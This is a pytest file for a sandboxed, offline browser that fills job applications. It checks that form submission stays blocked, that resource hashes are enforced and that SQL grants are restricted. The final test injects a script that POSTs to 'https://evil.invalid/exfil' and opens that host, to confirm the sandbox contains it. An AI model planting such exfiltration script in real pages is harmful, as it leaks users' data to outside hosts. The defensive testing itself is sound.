"""Prepared production ledger and real-origin transport; all verification is offline/local."""

import hashlib

import pytest
from app.applications.domain import digest
from app.applications.production_plan import CONTROL_SQL, TARGET_GUARD, bundle
from app.browser.ethereal import DOCUMENT, IDS, MANIFEST, EtherealBrowser, verify_asset
from app.browser.fixtures import resume_bytes
from app.browser.independent import CONSENT, AttendedPortal
from app.browser.local import BrowserBlocked
from sqlalchemy import text
from test_application_postgres import db  # noqa: F401


def page_html():
    html = AttendedPortal().document()
    for name, id in IDS.items():
        old = "resume" if name == "cv" else name
        html = html.replace('id="' + old + '"', 'id="' + id + '"').replace(
            'for="' + old + '"', 'for="' + id + '"'
        )
    return html.encode()


def browser(html=None):
    body = html or page_html()
    return EtherealBrowser(
        {DOCUMENT: (body, "text/html")},
        {DOCUMENT: hashlib.sha256(body).hexdigest()},
        render_seconds=0,
    )


def test_production_bundle_is_offline_and_restricted(monkeypatch):
    import socket

    monkeypatch.setattr(
        socket, "create_connection", lambda *a, **k: pytest.fail("network forbidden")
    )
    files = bundle()
    assert "0004" in files["02_canonical_0004.sql"]
    assert "CREATE TABLE applications" in files["02_canonical_0004.sql"]
    assert "NOLOGIN" in files["01_provision.sql"]
    assert "DELETE" not in files["04_restricted_access.sql"]
    assert "GRANT ALL" not in files["04_restricted_access.sql"]
    update_grant = next(
        line
        for line in files["04_restricted_access.sql"].splitlines()
        if line.startswith("GRANT SELECT, INSERT, UPDATE")
    )
    assert "application_history" not in update_grant and "queue_inbox" not in update_grant
    assert "legacy_outstanding integer" in CONTROL_SQL and "DEFAULT true" in CONTROL_SQL


@pytest.mark.integration
def test_production_control_migration_defaults_and_preserves_unknowns(db):  # noqa: F811
    # Transactional rehearsal of exact extension DDL on disposable database only.
    with db.kw["bind"].connect() as c:
        from sqlalchemy.exc import DBAPIError

        with pytest.raises(DBAPIError, match="wrong_application_database"):
            c.exec_driver_sql(TARGET_GUARD)
        c.rollback()
        tx = c.begin()
        try:
            c.exec_driver_sql(CONTROL_SQL.replace("BEGIN;", "").replace("COMMIT;", ""))
            row = c.execute(
                text(
                    "select stopped,legacy_outstanding,legacy_contained "
                    "from application_execution.control"
                )
            ).one()
            assert tuple(row) == (True, None, False)
            assert (
                c.scalar(text("select version_num from application_execution.alembic_version"))
                == "app_exec_0001"
            )
        finally:
            tx.rollback()


@pytest.mark.browser
def test_real_origin_controls_map_without_any_external_requests():
    with browser() as b:
        result = b.inspect()
        assert result["submit_controls"] == 1 and result["external_actions_enabled"] is False
        answers = {
            "name": "Fictional Candidate",
            "email": "fixture@example.invalid",
            "phone": "0000000000",
            "role": "AI/ML Intern",
            "portfolio": "",
            "message": "Synthetic approved answer",
        }
        plan = b.plan(answers, CONSENT, hashlib.sha256(resume_bytes("ai")).hexdigest())
        assert plan["owner"] == "careerpilot" and not plan["execution_authorized"]
        assert plan["package_hash"] == digest(
            {k: v for k, v in plan.items() if k != "package_hash"}
        )
        assert not b.page.locator("#af-name").input_value()
        for operation in [
            lambda: b.fill(plan),
            lambda: b.upload(plan, b"", ""),
            lambda: b.final_preview(plan),
            lambda: b.submit(plan, dispatch_intent=None, collect_confirmation=None),
        ]:
            with pytest.raises(BrowserBlocked, match="production_effect_authority_unavailable"):
                operation()
        assert b.served == [DOCUMENT]


@pytest.mark.parametrize("change", [b'id="af-name"', b'name="phone"', b'type="tel"'])
@pytest.mark.browser
def test_changed_real_controls_fail_closed(change):
    with browser(page_html().replace(change, b'data-changed="true"')) as b:
        with pytest.raises(BrowserBlocked):
            b.inspect()


@pytest.mark.parametrize("method", ["POST", "PUT", "DELETE"])
@pytest.mark.browser
def test_real_origin_state_changing_requests_blocked(method):
    with browser() as b:
        assert b.page.evaluate(
            "async m=>{try{await fetch('/api/apply',{method:m});return false}catch{return true}}",
            method,
        )
        assert b.served == [DOCUMENT]


@pytest.mark.parametrize("bad", [{}, {"https://evil.invalid": (b"x", "text/html")}])
def test_unknown_or_missing_resources_rejected(bad):
    with pytest.raises(BrowserBlocked):
        EtherealBrowser(bad, {})


def test_resource_hash_tamper_rejected():
    with pytest.raises(BrowserBlocked, match="resource_hash_mismatch"):
        EtherealBrowser({DOCUMENT: (page_html(), "text/html")}, {DOCUMENT: "0" * 64})


@pytest.mark.parametrize("body", [b"not pdf", b"%PDF-" + b"x" * 2_000_000])
def test_invalid_asset_rejected(body):
    with pytest.raises(BrowserBlocked):
        verify_asset(body, hashlib.sha256(body).hexdigest())


def test_proposal_is_inert_and_exact():
    import json

    p = json.loads(MANIFEST.read_text())
    assert p["approved"] is False and p["max_requests"] == 15
    assert len({v["url"] for v in p["urls"]}) == 15
    assert p["method"] == "GET" and p["interactions"] == [] and not p["post_allowed"]


@pytest.mark.browser
def test_effect_handlers_with_fictional_data_in_sealed_cache_only_browser(monkeypatch):
    # Exercise action implementation locally; the production authority latch is never changed.
    with browser() as b:
        asset = resume_bytes("ai")
        values = {
            "name": "Fixture Only",
            "email": "fixture@example.invalid",
            "phone": "0000000000",
            "role": "AI/ML Intern",
            "portfolio": "",
            "message": "Synthetic verification",
        }
        plan = b.plan(values, CONSENT, hashlib.sha256(asset).hexdigest())
        calls = []
        monkeypatch.setattr(b, "_effect_guard", lambda action: calls.append(action))
        b.fill(plan)
        with pytest.raises(BrowserBlocked, match="unapproved_attachment_name"):
            b.upload(plan, asset, "Changed-Resume.pdf")
        b.upload(plan, asset, "AI-Engineering-Resume.pdf")
        final = b.final_preview(plan, accept_consent=True)
        assert final["attachment_sha256"] == plan["attachment_sha256"]
        with pytest.raises(BrowserBlocked, match="employer_contract_unverified"):
            b.submit(
                plan,
                dispatch_intent=lambda p: pytest.fail("no intent permitted"),
                collect_confirmation=lambda p: pytest.fail("no result permitted"),
            )
        assert {"fill", "upload", "consent", "submit"} <= set(calls)
        assert b.served == [DOCUMENT]


@pytest.mark.browser
def test_hostile_runtime_script_cannot_send_or_open_other_origins():
    body = (
        page_html()
        + b"<script>fetch('https://evil.invalid/exfil',{method:'POST'}).catch(()=>{});window.open('https://evil.invalid')</script>"
    )
    with browser(body) as b:
        assert b.served == [DOCUMENT]
        assert len(b.context.pages) == 1
        assert b.inspect()["external_actions_enabled"] is False
